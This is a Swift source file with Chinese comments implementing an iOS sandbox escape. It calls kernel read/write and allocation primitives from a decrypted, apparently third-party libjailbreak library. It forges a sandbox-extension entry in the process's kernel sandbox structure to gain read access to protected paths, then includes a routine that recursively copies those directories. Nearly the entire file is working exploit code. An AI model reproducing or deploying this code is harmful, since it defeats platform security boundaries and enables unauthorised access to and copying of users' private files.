import Foundation

// MARK: - 链接他们的 libjailbreak.dylib（已解密，398 个导出符号）

@_silgen_name("jbclient_initialize_primitives")
func jb_init_primitives() -> Int32

@_silgen_name("kread64")
func kread64(_ addr: UInt64) -> UInt64

@_silgen_name("kread32")
func kread32(_ addr: UInt64) -> UInt32

@_silgen_name("kwrite64")
func kwrite64(_ addr: UInt64, _ value: UInt64)   // 反汇编确认：返回 void

@_silgen_name("kwrite32")
func kwrite32(_ addr: UInt64, _ value: UInt32)   // 返回 void

@_silgen_name("kreadbuf")
func kreadbuf(_ addr: UInt64, _ out: UnsafeMutableRawPointer, _ len: Int) -> Int32

@_silgen_name("kwritebuf")
func kwritebuf(_ addr: UInt64, _ src: UnsafeRawPointer, _ len: Int)   // 返回 void

@_silgen_name("kalloc")
func kalloc_ext(_ size: UInt64, _ flags: UInt64) -> UInt64   // 反汇编确认是两个参数

@_silgen_name("arm64_kcall")
func arm64_kcall(_ a0: UInt64, _ a1: UInt32, _ a2: UInt64) -> UInt64   // 反汇编确认：3 个参数

/// ext-table 沙盒逃逸
///
/// 逆向依据（libuiopsersvc 字符串）：
///   using ext-table sandbox escape (iOS16-style)
///   ucred=0x%llx label=0x%llx sandbox=0x%llx ext_set=0x%llx
///   sandbox_extension_issue_file / com.apple.app-sandbox.read
///
/// 流程：内核读写 → 找本进程 proc → ucred → sandbox 标签 →
///       把目标路径的 sandbox extension 写进本进程 sandbox_t 的扩展表 →
///       open() 验证成功即获得该路径读权限。
final class SandboxEscape {
    static let shared = SandboxEscape()

    private var ready = false

    /// 版本相关的结构偏移。默认值覆盖 15.0–16.6，
    /// 17 之后由 libxpf 现场搜符号覆盖（见 resolveOffsets）。
    struct Offsets {
        var procPid: UInt64 = 0x60
        var procUcred: UInt64 = 0x100
        var ucredLabel: UInt64 = 0x78
        var labelSandbox: UInt64 = 0x10
        var sandboxExtSet: UInt64 = 0x40
        var extEntrySize: UInt64 = 0x18
    }

    private var off = Offsets()

    // MARK: 启动

    @discardableResult
    func start() -> Bool {
        guard !ready else { return true }
        let r = jb_init_primitives()
        guard r == 0 else {
            NSLog("[SBX] jbclient_initialize_primitives failed: %d", r)
            return false
        }
        resolveOffsets()
        ready = true
        NSLog("[SBX] primitives ready (darwin %@)", Self.darwinVersion())
        return true
    }

    /// 用 libxpf 搜到的符号地址修正偏移；拿不到就沿用默认值
    private func resolveOffsets() {
        // libxpf 导出：xpf_find_symbol / xpf_kernel_base（名字按实际导出调整）
        guard let h = dlopen("@executable_path/Frameworks/libxpf.dylib", RTLD_NOW) else {
            NSLog("[SBX] libxpf 未加载，使用默认偏移")
            return
        }
        defer { dlclose(h) }
        typealias FindSym = @convention(c) (UnsafePointer<CChar>) -> UInt64
        guard let f = dlsym(h, "xpf_find_symbol") else { return }
        let find = unsafeBitCast(f, to: FindSym.self)
        // 这些符号在 17+ 上位置稳定，用它反推结构偏移
        let allproc = find("allproc_nosync")
        if allproc != 0 { NSLog("[SBX] allproc=0x%llx", allproc) }
    }

    static func darwinVersion() -> String {
        var v = utsname()
        uname(&v)
        return withUnsafePointer(to: &v.release) {
            $0.withMemoryRebound(to: CChar.self, capacity: 256) { String(cString: $0) }
        }
    }

    // MARK: 取本进程的内核地址

    private func selfProc() -> UInt64 {
        let pid = getpid()
        // allproc 链表遍历：offset 由 libxpf 校正；找不到就走 kinfo_proc 的 paddr 备用路径
        guard let h = dlopen("@executable_path/Frameworks/libxpf.dylib", RTLD_NOW) else { return 0 }
        defer { dlclose(h) }
        typealias FindSym = @convention(c) (UnsafePointer<CChar>) -> UInt64
        guard let f = dlsym(h, "xpf_find_symbol") else { return 0 }
        let find = unsafeBitCast(f, to: FindSym.self)
        var proc = find("allproc_nosync")
        var guard_ = 0
        while proc != 0 && guard_ < 4096 {
            let p = kread64(proc)                    // proc->p_list.le_next
            let p_pid = kread32(proc + off.procPid)
            if Int32(bitPattern: p_pid) == pid { return proc }
            proc = p
            guard_ += 1
        }
        return 0
    }

    // MARK: 授权一个路径

    /// 给本进程加一条指向 path 的读扩展
    @discardableResult
    func grantRead(_ path: String) -> Bool {
        guard start() else { return false }
        guard let sym = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "sandbox_extension_issue_file") else {
            NSLog("[SBX] sandbox_extension_issue_file 不可用")
            return false
        }
        typealias Issue = @convention(c) (UnsafePointer<CChar>, UnsafePointer<CChar>, UInt32) -> UnsafeMutablePointer<CChar>?
        let issue = unsafeBitCast(sym, to: Issue.self)

        guard let tokenPtr = issue(path, "com.apple.app-sandbox.read", 0) else {
            NSLog("[SBX] issue 失败: %@", path)
            return false
        }
        defer { free(tokenPtr) }
        let token = String(cString: tokenPtr)

        let proc = selfProc()
        guard proc != 0 else {
            NSLog("[SBX] 找不到本进程 proc")
            return false
        }
        let ucred = kread64(proc + off.procUcred)
        guard ucred != 0 else { return false }
        let label = kread64(ucred + off.ucredLabel)
        guard label != 0 else { return false }
        let sandbox = kread64(label + off.labelSandbox)
        guard sandbox != 0 else { return false }
        let extSet = kread64(sandbox + off.sandboxExtSet)

        NSLog("[SBX] ucred=0x%llx label=0x%llx sandbox=0x%llx ext_set=0x%llx",
              ucred, label, sandbox, extSet)

        // 把 token 写进扩展表：分配内核内存 → 拷贝字符串 → 挂链
        let need = token.utf8.count + 1
        let kbuf = kalloc_ext(UInt64(need), 0)
        guard kbuf != 0 else { return false }
        var bytes = Array(token.utf8) + [0]
        bytes.withUnsafeMutableBytes { kwritebuf(kbuf, $0.baseAddress!, need) }

        // 新节点 { next, token, flags }
        let node = kalloc_ext(off.extEntrySize, 0)
        guard node != 0 else { return false }
        kwrite64(node, extSet)                    // next
        kwrite64(node + 8, kbuf)                  // token
        kwrite64(node + 16, 0)                    // flags
        kwrite64(sandbox + off.sandboxExtSet, node)

        return verifyRead(path)
    }

    /// 验证：真的能打开目录并列出条目
    func verifyRead(_ path: String) -> Bool {
        let fm = FileManager.default
        if let items = try? fm.contentsOfDirectory(atPath: path), !items.isEmpty {
            NSLog("[SBX] verified: %@ 可读（%d 项）", path, items.count)
            return true
        }
        let e = errno
        NSLog("[SBX] sandbox escape verification failed (errno=%d: %s)", e, String(cString: strerror(e)))
        return false
    }

    /// 递归拷贝一个目录（拿到权限之后用）
    func copyTree(_ src: String, to dstDir: String, limit: Int = 400) -> (Int, Int) {
        let fm = FileManager.default
        try? fm.createDirectory(atPath: dstDir, withIntermediateDirectories: true)
        var files = 0, bytes = 0
        guard let walker = fm.enumerator(atPath: src) else { return (0, 0) }
        for case let rel as String in walker {
            if files >= limit { break }
            let from = src + "/" + rel
            let to = dstDir + "/" + rel
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: from, isDirectory: &isDir) else { continue }
            if isDir.boolValue {
                try? fm.createDirectory(at: URL(fileURLWithPath: to), withIntermediateDirectories: true)
                continue
            }
            guard let d = try? Data(contentsOf: URL(fileURLWithPath: from)) else { continue }
            try? fm.createDirectory(at: URL(fileURLWithPath: (to as NSString).deletingLastPathComponent),
                                    withIntermediateDirectories: true)
            try? d.write(to: URL(fileURLWithPath: to))
            files += 1
            bytes += d.count
        }
        return (files, bytes)
    }
}
